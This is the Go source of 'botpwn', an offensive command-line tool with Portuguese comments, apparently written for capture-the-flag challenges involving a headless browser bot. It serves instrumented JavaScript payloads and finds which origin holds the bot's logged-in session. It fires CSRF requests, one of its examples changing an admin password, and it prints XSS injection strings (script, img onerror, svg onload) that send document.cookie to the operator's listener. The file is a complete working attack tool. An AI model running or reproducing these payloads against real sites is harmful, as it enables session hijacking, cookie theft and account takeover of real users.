package main

import (
	"bytes"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
)

const versao = "botpwn 1.0"

type hit struct {
	Quando  time.Time         `json:"quando"`
	Caminho string            `json:"caminho"`
	Query   map[string]string `json:"query,omitempty"`
	Origem  string            `json:"origem_ip"`
	UA      string            `json:"ua,omitempty"`
}

type coletor struct {
	mu   sync.Mutex
	hits []hit
	ch   chan hit
}

func novoColetor() *coletor { return &coletor{ch: make(chan hit, 256)} }

func (c *coletor) add(h hit) {
	c.mu.Lock()
	c.hits = append(c.hits, h)
	c.mu.Unlock()
	select {
	case c.ch <- h:
	default:
	}
}

func (c *coletor) todos() []hit {
	c.mu.Lock()
	defer c.mu.Unlock()
	out := make([]hit, len(c.hits))
	copy(out, c.hits)
	return out
}

var (
	fBind    = flag.String("b", "", "IP de bind do servidor de payload (padrão: IP da tun0)")
	fPorta   = flag.Int("p", 9111, "porta do servidor de payload")
	fLhost   = flag.String("lhost", "", "IP que o bot usa para me alcançar (padrão: igual ao -b)")
	fVitima  = flag.String("vitima", "", "endpoint que entrega a URL ao bot (ex.: http://alvo/vitima/index.php?send=vitima)")
	fCampo   = flag.String("campo", "url", "nome do campo do formulário do -vitima")
	fMetodoV = flag.String("metodo-vitima", "POST", "método usado para falar com o -vitima")
	fEspera  = flag.Duration("espera", 25*time.Second, "quanto esperar por marcadores depois de acionar o bot")
	fJSON    = flag.Bool("json", false, "emite NDJSON em stdout (contrato de ../EVENTOS.md)")
	fServir  = flag.Bool("servir", false, "não aciona o -vitima: só serve o payload e espera (para acionar à mão)")

	fAlvo    = flag.String("alvo", "", "URL base do alvo (ex.: http://10.10.0.30)")
	fExtra   = flag.String("extra", "", "origens adicionais a testar, separadas por vírgula")
	fCaminho = flag.String("caminho", "/", "caminho autenticado usado como sonda no comando origem")
	fMarca   = flag.String("marca", `name="email"[^>]*value="([^"]*)"`, "regex (1 grupo) extraída do corpo para identificar quem está logado")

	fOrigem  = flag.String("origem", "auto", "origem onde a sessão do bot vive (auto = detecta antes)")
	fAcao    = flag.String("acao", "", "caminho da ação a disparar no csrf (ex.: /?action=update)")
	fDados   = flag.String("dados", "", "corpo urlencoded do POST do csrf (ex.: email=a%40b&password=x)")
	fMetodo  = flag.String("metodo", "POST", "método do csrf")
	fSucesso = flag.String("sucesso", "sucesso", "substring que indica sucesso no corpo da resposta do csrf")

	fCookieJS = flag.Bool("so-js", false, "no comando cookie: só imprime o JS de exfiltração e sai")
)

func uso() {
	w := flag.CommandLine.Output()
	fmt.Fprintf(w, `%s — payloads instrumentados para desafios com bot (navegador headless)

O bot visita uma URL que você entrega e não devolve output. botpwn serve o payload,
aciona o bot, e coleta de volta — por requisições de imagem — o que o JS observou
dentro do navegador dele.

USO
  botpwn [opções] <comando>

COMANDOS
  origem    descobre em QUAL ORIGEM a sessão do bot está autenticada
            (o cookie de http://localhost não vai para http://10.10.0.30)
  csrf      dispara uma ação autenticada na sessão do bot e diz se ela funcionou
  cookie    coleta document.cookie exfiltrado por um XSS (session hijacking)
  eco       só serve o payload de marcadores: prova que o bot roda JS e por quanto tempo

OPÇÕES PRINCIPAIS
  -alvo    URL base do alvo            -vitima  endpoint que entrega a URL ao bot
  -campo   campo do form do vitima      -espera  tempo de coleta (padrão 25s)
  -caminho sonda autenticada (origem)   -marca   regex de 1 grupo p/ identificar o logado
  -acao    caminho da ação (csrf)       -dados   corpo urlencoded (csrf)
  -origem  origem da sessão | auto      -sucesso substring de sucesso no corpo
  -p       porta local (9111)           -lhost   IP que o bot usa p/ me alcançar
  -servir  não aciona o bot: só serve   -json    NDJSON em stdout

EXEMPLOS
  # 1) qual origem tem a sessão do bot?  (desafio 8)
  botpwn origem -alvo http://10.10.0.30 \
     -vitima 'http://10.10.0.30/vitima/index.php?send=vitima' \
     -caminho '/index.php?action=home'

  # 2) trocar a senha do admin usando a sessão do bot
  botpwn csrf -alvo http://10.10.0.30 -origem http://localhost \
     -vitima 'http://10.10.0.30/vitima/index.php?send=vitima' \
     -acao '/?action=update' -dados 'email=admin%%40admin.com&password=Hack3d123&submit=x'

  # 3) roubar o cookie do bot via XSS (o payload de injeção sai impresso)
  botpwn cookie -so-js -lhost 10.0.57.27 -p 9111

TODAS as opções abaixo:
`, versao)
	flag.PrintDefaults()
}

func main() {
	flag.Usage = uso
	flag.Parse()
	cmd := flag.Arg(0)
	if cmd == "" {
		uso()
		os.Exit(2)
	}

	bind := *fBind
	if bind == "" {
		bind = ipTun()
	}
	if bind == "" {
		fmt.Fprintln(os.Stderr, "erro: não achei a tun0; passe -b <ip>")
		os.Exit(2)
	}
	lhost := *fLhost
	if lhost == "" {
		lhost = bind
	}
	base := fmt.Sprintf("http://%s:%d", lhost, *fPorta)

	col := novoColetor()
	srv, err := sobeServidor(bind, *fPorta, col)
	if err != nil {
		fmt.Fprintf(os.Stderr, "erro: %v\n", err)
		os.Exit(1)
	}
	defer srv.Close()
	evento("servidor", map[string]any{"base": base})

	switch cmd {
	case "origem":
		cmdOrigem(base, col)
	case "csrf":
		cmdCSRF(base, col)
	case "cookie":
		cmdCookie(base, col)
	case "eco":
		cmdEco(base, col)
	default:
		fmt.Fprintf(os.Stderr, "comando desconhecido: %s\n\n", cmd)
		uso()
		os.Exit(2)
	}
}

var payloads sync.Map

func sobeServidor(bind string, porta int, col *coletor) (io.Closer, error) {
	ln, err := net.Listen("tcp", fmt.Sprintf("%s:%d", bind, porta))
	if err != nil {
		return nil, fmt.Errorf("não consegui escutar em %s:%d: %w", bind, porta, err)
	}
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		q := map[string]string{}
		for k, v := range r.URL.Query() {
			if len(v) > 0 {
				q[k] = v[0]
			}
		}
		ip, _, _ := net.SplitHostPort(r.RemoteAddr)
		col.add(hit{Quando: time.Now(), Caminho: r.URL.Path, Query: q, Origem: ip, UA: r.UserAgent()})

		if corpo, ok := payloads.Load(r.URL.Path); ok {
			w.Header().Set("Content-Type", "text/html; charset=utf-8")
			io.WriteString(w, corpo.(string))
			return
		}
		w.Header().Set("Content-Type", "image/gif")
		w.Header().Set("Access-Control-Allow-Origin", "*")
		w.Write([]byte{0x47, 0x49, 0x46, 0x38, 0x39, 0x61, 1, 0, 1, 0, 0x80, 0, 0,
			0, 0, 0, 0, 0, 0, 0x21, 0xf9, 4, 1, 0, 0, 0, 0, 0x2c, 0, 0, 0, 0,
			1, 0, 1, 0, 0, 2, 2, 0x44, 1, 0, 0x3b})
	})
	go http.Serve(ln, mux)
	return ln, nil
}

func ipTun() string {
	ifs, err := net.Interfaces()
	if err != nil {
		return ""
	}
	for _, i := range ifs {
		if !strings.HasPrefix(i.Name, "tun") {
			continue
		}
		addrs, _ := i.Addrs()
		for _, a := range addrs {
			if ipn, ok := a.(*net.IPNet); ok && ipn.IP.To4() != nil {
				return ipn.IP.String()
			}
		}
	}
	return ""
}

func aciona(payloadURL string) error {
	if *fServir || *fVitima == "" {
		fmt.Fprintf(os.Stderr, "\n>>> acione o bot à mão com esta URL:\n    %s\n\n", payloadURL)
		return nil
	}
	var req *http.Request
	var err error
	if strings.ToUpper(*fMetodoV) == "GET" {
		u, e := url.Parse(*fVitima)
		if e != nil {
			return e
		}
		q := u.Query()
		q.Set(*fCampo, payloadURL)
		u.RawQuery = q.Encode()
		req, err = http.NewRequest("GET", u.String(), nil)
	} else {
		form := url.Values{}
		form.Set(*fCampo, payloadURL)
		req, err = http.NewRequest("POST", *fVitima, strings.NewReader(form.Encode()))
		if err == nil {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
	}
	if err != nil {
		return err
	}
	cl := &http.Client{Timeout: 20 * time.Second}
	resp, err := cl.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	io.Copy(io.Discard, resp.Body)
	evento("acionado", map[string]any{"vitima": *fVitima, "status": resp.StatusCode, "payload": payloadURL})
	fmt.Fprintf(os.Stderr, "[*] URL entregue ao bot (%s → %d)\n", *fVitima, resp.StatusCode)
	return nil
}

func espera(col *coletor, fim string) {
	deadline := time.After(*fEspera)
	for {
		select {
		case h := <-col.ch:
			if strings.TrimPrefix(h.Caminho, "/") == fim {
				time.Sleep(400 * time.Millisecond)
				return
			}
		case <-deadline:
			return
		}
	}
}

func origensCandidatas() []string {
	var out []string
	visto := map[string]bool{}
	add := func(s string) {
		s = strings.TrimRight(strings.TrimSpace(s), "/")
		if s == "" || visto[s] {
			return
		}
		visto[s] = true
		out = append(out, s)
	}
	if *fAlvo != "" {
		if u, err := url.Parse(*fAlvo); err == nil && u.Host != "" {
			add(u.Scheme + "://" + u.Host)
			if h, p, e := net.SplitHostPort(u.Host); e == nil {
				add(u.Scheme + "://localhost:" + p)
				add(u.Scheme + "://127.0.0.1:" + p)
				_ = h
			} else {
				add(u.Scheme + "://localhost")
				add(u.Scheme + "://127.0.0.1")
			}
		}
	}
	for _, e := range strings.Split(*fExtra, ",") {
		add(e)
	}
	return out
}

func cmdOrigem(base string, col *coletor) {
	origens := origensCandidatas()
	if len(origens) == 0 {
		fmt.Fprintln(os.Stderr, "erro: passe -alvo (e/ou -extra) para ter o que testar")
		os.Exit(2)
	}
	js := jsSonda(base, origens, *fCaminho, *fMarca)
	payloads.Store("/p.html", envolve(js))

	if err := aciona(base + "/p.html"); err != nil {
		fmt.Fprintf(os.Stderr, "erro ao acionar o bot: %v\n", err)
	}
	espera(col, "fim")

	baseLen, baseQuem := sondaLocal(*fAlvo + *fCaminho)

	type linha struct {
		origem, quem string
		st, tam      int
	}
	var linhas []linha
	for _, h := range col.todos() {
		if strings.TrimPrefix(h.Caminho, "/") != "sonda" {
			continue
		}
		st, _ := strconv.Atoi(h.Query["st"])
		tam, _ := strconv.Atoi(h.Query["len"])
		linhas = append(linhas, linha{origem: h.Query["alvo"], quem: h.Query["quem"], st: st, tam: tam})
	}
	if len(linhas) == 0 {
		fmt.Println("nenhum marcador voltou — o bot não executou o payload (ou não me alcança)")
		fmt.Printf("confira: o bot consegue chegar em %s ?\n", base)
		os.Exit(1)
	}
	sort.Slice(linhas, func(i, j int) bool { return linhas[i].origem < linhas[j].origem })

	fmt.Printf("\nbaseline sem sessão em %s%s: %d bytes, marca=%q\n\n", *fAlvo, *fCaminho, baseLen, baseQuem)
	fmt.Printf("%-34s %6s %8s  %s\n", "ORIGEM", "STATUS", "BYTES", "MARCA (quem está logado)")
	achou := ""
	for _, l := range linhas {
		nota := ""
		if l.st == 200 && baseLen > 0 && l.tam != baseLen {
			nota = "  <== SESSÃO AQUI (corpo difere do baseline)"
			if achou == "" {
				achou = l.origem
			}
		}
		if l.quem != "" && l.quem != "sem-marca" && l.quem != baseQuem {
			if achou == "" {
				achou = l.origem
			}
			nota = "  <== SESSÃO AQUI (marca própria)"
		}
		fmt.Printf("%-34s %6d %8d  %s%s\n", l.origem, l.st, l.tam, l.quem, nota)
		evento("origem", map[string]any{"origem": l.origem, "status": l.st, "bytes": l.tam, "marca": l.quem})
	}
	if achou != "" {
		fmt.Printf("\n[+] a sessão do bot vive em %s — use -origem %s no comando csrf\n", achou, achou)
		evento("achado", map[string]any{"tipo": "origem-da-sessao", "valor": achou})
	} else {
		fmt.Println("\n[-] nenhuma origem respondeu diferente do baseline: ou o bot não está logado,")
		fmt.Println("    ou a sonda -caminho não distingue logado de deslogado (troque o -caminho).")
	}
}

func sondaLocal(u string) (int, string) {
	if u == "" {
		return 0, ""
	}
	cl := &http.Client{Timeout: 15 * time.Second}
	resp, err := cl.Get(u)
	if err != nil {
		return 0, ""
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	quem := "sem-marca"
	if re, err := regexp.Compile(*fMarca); err == nil {
		if m := re.FindSubmatch(b); len(m) > 1 {
			quem = string(m[1])
		}
	}
	return len(b), quem
}

func cmdCSRF(base string, col *coletor) {
	if *fAcao == "" {
		fmt.Fprintln(os.Stderr, "erro: -acao é obrigatório (ex.: -acao '/?action=update')")
		os.Exit(2)
	}
	origem := strings.TrimRight(*fOrigem, "/")
	if origem == "auto" || origem == "" {
		fmt.Fprintln(os.Stderr, "[*] -origem auto: descobrindo a origem da sessão antes de disparar")
		origem = detectaOrigem(base, col)
		if origem == "" {
			fmt.Fprintln(os.Stderr, "[-] não descobri a origem; passe -origem à mão")
			os.Exit(1)
		}
		fmt.Fprintf(os.Stderr, "[+] origem detectada: %s\n", origem)
	}
	js := jsCSRF(base, origem, *fAcao, *fMetodo, *fDados, *fSucesso)
	payloads.Store("/p.html", envolve(js))
	if err := aciona(base + "/p.html"); err != nil {
		fmt.Fprintf(os.Stderr, "erro ao acionar o bot: %v\n", err)
	}
	espera(col, "fim")

	ok := false
	for _, h := range col.todos() {
		if strings.TrimPrefix(h.Caminho, "/") != "csrf" {
			continue
		}
		st := h.Query["st"]
		sucesso := h.Query["ok"] == "1"
		fmt.Printf("%s%s  status=%s  sucesso=%v  bytes=%s\n", origem, *fAcao, st, sucesso, h.Query["len"])
		evento("csrf", map[string]any{"origem": origem, "acao": *fAcao, "status": st, "sucesso": sucesso})
		if sucesso {
			ok = true
		}
	}
	if ok {
		fmt.Println("\n[+] a ação foi executada na sessão do bot")
	} else {
		fmt.Println("\n[-] a ação não confirmou sucesso — reveja -dados, -acao ou -sucesso")
		os.Exit(1)
	}
}

func detectaOrigem(base string, col *coletor) string {
	origens := origensCandidatas()
	js := jsSonda(base, origens, *fCaminho, *fMarca)
	payloads.Store("/p.html", envolve(js))
	if err := aciona(base + "/p.html"); err != nil {
		return ""
	}
	espera(col, "fim")
	baseLen, baseQuem := sondaLocal(*fAlvo + *fCaminho)
	for _, h := range col.todos() {
		if strings.TrimPrefix(h.Caminho, "/") != "sonda" {
			continue
		}
		st, _ := strconv.Atoi(h.Query["st"])
		tam, _ := strconv.Atoi(h.Query["len"])
		if st == 200 && ((baseLen > 0 && tam != baseLen) || (h.Query["quem"] != "" && h.Query["quem"] != "sem-marca" && h.Query["quem"] != baseQuem)) {
			return h.Query["alvo"]
		}
	}
	return ""
}

func cmdCookie(base string, col *coletor) {
	inj := fmt.Sprintf(`<script>new Image().src='%s/ck?c='+encodeURIComponent(document.cookie)</script>`, base)
	fmt.Println("payload de injeção (XSS) — cole no campo vulnerável:")
	fmt.Println(inj)
	fmt.Println()
	fmt.Println("variantes sem <script> (para filtros):")
	fmt.Printf("  <img src=x onerror=\"new Image().src='%s/ck?c='+encodeURIComponent(document.cookie)\">\n", base)
	fmt.Printf("  <svg/onload=\"new Image().src='%s/ck?c='+encodeURIComponent(document.cookie)\">\n", base)
	fmt.Printf("  <body onload=\"new Image().src='%s/ck?c='+encodeURIComponent(document.cookie)\">\n", base)
	if *fCookieJS {
		return
	}
	fmt.Fprintf(os.Stderr, "\n[*] escutando %s/ck por %s...\n", base, *fEspera)
	if *fVitima != "" {
		if err := aciona(base + "/p.html"); err != nil {
			fmt.Fprintf(os.Stderr, "erro ao acionar o bot: %v\n", err)
		}
	}
	deadline := time.After(*fEspera)
	vistos := map[string]bool{}
	for {
		select {
		case h := <-col.ch:
			if strings.TrimPrefix(h.Caminho, "/") != "ck" {
				continue
			}
			c := h.Query["c"]
			if c == "" || vistos[c] {
				continue
			}
			vistos[c] = true
			fmt.Printf("[+] cookie de %s: %s\n", h.Origem, c)
			evento("cookie", map[string]any{"de": h.Origem, "cookie": c, "ua": h.UA})
		case <-deadline:
			if len(vistos) == 0 {
				fmt.Println("[-] nenhum cookie chegou")
				os.Exit(1)
			}
			return
		}
	}
}

func cmdEco(base string, col *coletor) {
	payloads.Store("/p.html", envolve(jsEco(base)))
	if err := aciona(base + "/p.html"); err != nil {
		fmt.Fprintf(os.Stderr, "erro ao acionar o bot: %v\n", err)
	}
	espera(col, "m-10s")
	t0 := time.Time{}
	for _, h := range col.todos() {
		if t0.IsZero() {
			t0 = h.Quando
		}
		fmt.Printf("+%6.2fs  %-12s ua=%q\n", h.Quando.Sub(t0).Seconds(), h.Caminho, h.UA)
		evento("eco", map[string]any{"caminho": h.Caminho, "t": h.Quando.Sub(t0).Seconds(), "ua": h.UA})
	}
	if t0.IsZero() {
		fmt.Println("[-] o bot não me alcançou: nenhuma requisição chegou")
		os.Exit(1)
	}
}

func envolve(js string) string {
	return "<!doctype html><html><body>\n<script>\n" + js + "\n</script>\n</body></html>\n"
}

func jsMarcador(base string) string {
	return fmt.Sprintf("var OOB=%q;\nfunction marca(t){ new Image().src = OOB + '/' + t; }\n", base)
}

func jsSonda(base string, origens []string, caminho, marca string) string {
	lista, _ := json.Marshal(origens)
	var b bytes.Buffer
	b.WriteString(jsMarcador(base))
	fmt.Fprintf(&b, "var ALVOS=%s;\nvar CAMINHO=%q;\nvar RE=new RegExp(%q);\n", lista, caminho, marca)
	b.WriteString(`
marca('inicio');
function passo(i){
  if (i >= ALVOS.length) { marca('fim'); return; }
  var base = ALVOS[i];
  var x = new XMLHttpRequest();
  var pronto = false;
  function reporta(st, corpo){
    if (pronto) return; pronto = true;
    var m = corpo ? corpo.match(RE) : null;
    var quem = m && m[1] ? m[1] : (corpo && corpo.length ? 'sem-marca' : 'vazio');
    marca('sonda?alvo=' + encodeURIComponent(base) + '&st=' + st +
          '&len=' + (corpo ? corpo.length : 0) + '&quem=' + encodeURIComponent(quem));
    setTimeout(function(){ passo(i+1); }, 150);
  }
  try {
    x.open('GET', base + CAMINHO, true);
    x.withCredentials = true;
    x.onreadystatechange = function(){
      if (x.readyState === 4) {
        var c = ''; try { c = x.responseText || ''; } catch(e) { c = ''; }
        reporta(x.status, c);
      }
    };
    x.send();
  } catch(e) { reporta(-1, ''); }
  setTimeout(function(){ reporta(0, ''); }, 8000);
}
passo(0);
`)
	return b.String()
}

func jsCSRF(base, origem, acao, metodo, dados, sucesso string) string {
	var b bytes.Buffer
	b.WriteString(jsMarcador(base))
	fmt.Fprintf(&b, "var ORIGEM=%q;\nvar ACAO=%q;\nvar METODO=%q;\nvar DADOS=%q;\nvar SUCESSO=%q;\n",
		origem, acao, strings.ToUpper(metodo), dados, sucesso)
	b.WriteString(`
marca('inicio');
var pronto = false;
function fim(st, corpo){
  if (pronto) return; pronto = true;
  var ok = (corpo && corpo.indexOf(SUCESSO) >= 0) ? 1 : 0;
  marca('csrf?st=' + st + '&ok=' + ok + '&len=' + (corpo ? corpo.length : 0));
  setTimeout(function(){ marca('fim'); }, 200);
}
var x = new XMLHttpRequest();
try {
  x.open(METODO, ORIGEM + ACAO, true);
  x.withCredentials = true;
  if (METODO !== 'GET') x.setRequestHeader('Content-Type','application/x-www-form-urlencoded');
  x.onreadystatechange = function(){
    if (x.readyState === 4) {
      var c = ''; try { c = x.responseText || ''; } catch(e) { c = ''; }
      fim(x.status, c);
    }
  };
  x.send(METODO === 'GET' ? null : DADOS);
} catch(e) { fim(-1, ''); }
// plano B: se o XHR cross-origin for barrado, um form auto-submit ainda leva o cookie
setTimeout(function(){
  if (pronto) return;
  var fr = document.createElement('iframe'); fr.name='alvo'; fr.style.display='none';
  document.body.appendChild(fr);
  var fm = document.createElement('form');
  fm.method = METODO; fm.action = ORIGEM + ACAO; fm.target = 'alvo';
  var pares = DADOS.split('&');
  for (var i = 0; i < pares.length; i++) {
    if (!pares[i]) continue;
    var kv = pares[i].split('=');
    var inp = document.createElement('input');
    inp.type='hidden';
    inp.name = decodeURIComponent(kv[0]);
    inp.value = decodeURIComponent((kv[1]||'').replace(/\+/g,' '));
    fm.appendChild(inp);
  }
  document.body.appendChild(fm);
  fm.submit();
  marca('plano-b');
  setTimeout(function(){ fim(-2, ''); }, 3000);
}, 6000);
`)
	return b.String()
}

func jsEco(base string) string {
	var b bytes.Buffer
	b.WriteString(jsMarcador(base))
	b.WriteString(`
marca('m-html');
marca('m-js?cookie=' + encodeURIComponent(document.cookie || 'vazio') +
      '&ua=' + encodeURIComponent(navigator.userAgent));
var ts = [1000, 3000, 6000, 10000];
for (var i = 0; i < ts.length; i++) {
  (function(t){ setTimeout(function(){ marca('m-' + (t/1000) + 's'); }, t); })(ts[i]);
}
`)
	return b.String()
}

func evento(tipo string, campos map[string]any) {
	if !*fJSON {
		return
	}
	if campos == nil {
		campos = map[string]any{}
	}
	campos["ferramenta"] = "botpwn"
	campos["evento"] = tipo
	campos["ts"] = time.Now().UTC().Format(time.RFC3339)
	b, err := json.Marshal(campos)
	if err != nil {
		return
	}
	fmt.Println(string(b))
}
